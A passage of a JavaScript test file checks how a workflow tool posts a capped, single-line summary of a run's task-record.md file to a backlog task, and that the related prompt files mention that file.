    note: () => noteTaskRecord(record, { runTask: (args) => sent.push(args) }), done: () => fs.rmSync(record.artifacts, { recursive: true }) };
};

test('a changed record of a resumed run is noted as a new line, an unchanged or earlier text is not noted again', () => {
  const u = unit();
  u.write('first attempt');
  assert.equal(u.note().status, 'noted');
  u.note();
  u.write('first attempt, then the resumed run\n');
  u.note();
  u.write('first attempt');
  u.note();
  assert.deepEqual(u.sent, [noteLine('first attempt'), noteLine('first attempt, then the resumed run')]);
  u.done();
});

test('a text over the cap is cut with a marker that names the file relative to the run and the full length', () => {
  const exact = unit();
  exact.write(`${'x'.repeat(MAX_RECORD_CHARS)}\n`);
  exact.note();
  assert.deepEqual(exact.sent, [noteLine('x'.repeat(MAX_RECORD_CHARS))], 'the cap itself is not cut');
  const over = unit();
  over.write(`${'x'.repeat(MAX_RECORD_CHARS + 1500)}\n`);
  assert.equal(over.note().status, 'noted');
  assert.equal(over.sent[0][1], `Build record from run ${RUN}: ${'x'.repeat(MAX_RECORD_CHARS)} [cut at 6000 of 7500 characters; the whole text is task-record.md in the artifacts of run ${RUN}]`);
  assert.ok(!over.sent[0][1].includes(over.record.artifacts), 'no absolute path: hb task lesson would scrub it to <path>');
  exact.done();
  over.done();
});

test('the noted text is one line without a comment opener, and no task, no file, a blank file or an unreadable one never throws', () => {
  const none = unit('not a task');
  none.write('a record');
  assert.equal(none.note(), null, 'a run with no task has nowhere to note it');
  const u = unit('Backlog task DH-1 (version abc): title');
  assert.equal(u.note(), null, 'no file');
  u.write(' \r\n\t\n');
  assert.equal(u.note(), null, 'a blank file');
  assert.equal(noteTaskRecord({ run: RUN, provenance: { task: 'DH-1' } }, { runTask: () => assert.fail('no artifacts') }), null);
  assert.deepEqual([none.sent, u.sent], [[], []]);
  u.write('a\r\n\r\nb <!-- c\n\n  d\n');
  assert.equal(u.note().status, 'noted');
  assert.deepEqual(u.sent, [noteLine('a b < !-- c d')]);
  fs.rmSync(path.join(u.record.artifacts, 'task-record.md'));
  fs.mkdirSync(path.join(u.record.artifacts, 'task-record.md'));
  assert.match(u.note().error, /^EISDIR/);
  none.done();
  u.done();
});

test('the implement, fix and review prompts and task-fields.md name task-record.md and call its line the builder\'s statement', () => {
  const yaml = fs.readFileSync(path.join(ROOT, 'components/workflows/hornbook-task/hornbook-task.yaml'), 'utf8');
  const between = (from, to) => yaml.slice(yaml.indexOf(from), yaml.indexOf(to, yaml.indexOf(from) + from.length)).replace(/\s+/g, ' ');
  const prompts = { implement: between('  - id: implement\n', '  - id: implement-result'), review: between('        - id: review\n', '        - id: save-review'), fix: between('        - id: fix\n', '        - id: fix-check') };
  const fields = fs.readFileSync(path.join(ROOT, 'components/workflows/.shared/task-fields.md'), 'utf8').replace(/\s+/g, ' ');
  for (const [name, text] of [...Object.entries(prompts), ['task-fields.md', fields]]) {
    assert.ok(text.includes('task-record.md'), `${name} names task-record.md`);
    assert.ok(text.includes('Implementation Notes'), `${name} names the notes`);
    assert.match(text, /builder's (own )?statement, never a (coordinator )?decision/, `${name} says the line is not a decision`);
  }
  for (const name of ['implement', 'fix']) assert.ok(prompts[name].includes('write it all, no secret, to `$ARTIFACTS_DIR/task-record.md`'), `${name} tells the step to write the file`);
  assert.ok(prompts.review.includes('`$ARTIFACTS_DIR/task-record.md` meets it while the run goes'), 'review says the file meets such a criterion');
});
